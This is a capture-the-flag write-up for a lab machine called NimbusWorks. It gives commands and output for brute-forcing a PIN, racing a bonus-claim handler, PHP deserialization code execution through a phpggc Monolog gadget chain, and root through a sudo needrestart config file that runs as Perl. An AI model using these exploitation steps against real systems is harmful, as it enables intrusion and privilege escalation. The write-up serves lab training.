## The box

NimbusWorks is a hard Linux machine with a Java flavored web app on 8080, a support bot gated by a PIN, a bonus system with a race condition, and an internal PHP ops console behind a token. The chain is a PIN brute, a claimBonus race, PHP deserialization in the ops tool, and a config eval in needrestart under sudo.

## Recon

Port 8080 runs the main Gunicorn app with a GraphQL API. Port 8081 is a PHP console that refuses connections without an ops token:

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.100.234
PORT     STATE SERVICE
8080/tcp open  http-proxy
8081/tcp open  blackice-icecap
$ curl -s http://10.10.100.234:8081/
Forbidden
Missing or invalid access token. Unlock this from the NimbusWorks dashboard.
```

## The bot and the PIN

The main app has a support assistant, bob, gated by a four digit PIN. The PIN space is ten thousand and the app does not lock out, so a threaded brute force walks it in seconds:

```bash
$ python3 brute_pin.py
[*] Bruting user: bob.martinez
[+] FOUND (302): bob.martinez:0001
```

The PIN reseeds on every spawn, so this step is always a quick brute rather than a fixed value.

## The race, claimBonus on a virgin account

Inside the assistant there is a loyalty bonus you can claim. The handler checks your balance, sleeps 0.35 seconds, then writes the new balance. Two requests inside that window both pass the check. The important discovery was that this only works on a completely fresh account. After one normal sequential claim the backend stops honoring concurrent writes, so the storm has to be the very first claim:

```bash
$ python3 fire_virgin.py
round 0: cumulative successes=16 balance=500
$ # 16 concurrent claims landed inside the 0.35s window
$ python3 -c "... mutation { buyOpsAccess { success opsUrl message } }"
{"message":"Ops Console unlocked","opsUrl":"?token=3f82cde4e2cac53f528065905a2c457d","success":true}
```

![the NimbusWorks login page with the brute forced PIN](images/nimbusworks/login_filled.png)

## Deserialization in the ops tool

The ops tool has a profile import that base64 decodes its input and feeds it straight to unserialize(). That is a PHP object injection with whatever gadget chains the vendor libraries offer. The app bundles Monolog 1.4.1, and the phpggc Monolog/RCE2 chain fits: a BufferHandler wrapping a handler whose close, flush and handle chain ends in call_user_func(system, cmd). The nested BufferHandler still fires on destruct:

```bash
$ phpggc Monolog/RCE2 system 'id; cat /home/svc_ops/user.txt' -b > payload.b64
$ curl -s -X POST "http://10.10.100.234:8081/profile.php?token=3f82cd..." --data-urlencode "data@payload.b64"
uid=1001(svc_ops) gid=1001(svc_ops)
nestcon{nimbusworks_user_c3fbe9dc5961}
```

![the ops console import returning command output and the user flag](images/nimbusworks/ops_import_rce.png)

## Root, needrestart config eval

svc_ops has one sudo rule, needrestart with NOPASSWD. NeedRestart had its known interpreter scan paths stubbed out by the author, killing the obvious CVE-2024-48990 style abuse, and PERL5OPT is scrubbed by sudo. The path that still works is the config file loader. needrestart -c FILE evaluates the file as Perl as root:

```bash
$ echo 'system(q(cat /root/root.txt > /tmp/rf));' > /tmp/x/evil.conf
$ sudo needrestart -b -c /tmp/x/evil.conf -r l
$ cat /tmp/rf
nestcon{nimbusworks_root_95348560c503}
```

![the needrestart config eval reading the root flag](images/nimbusworks/t3_root.png)

The race lesson stuck with us: always attack a concurrency bug on a fresh instance, because a burned one may silently enforce the cap you are trying to break.
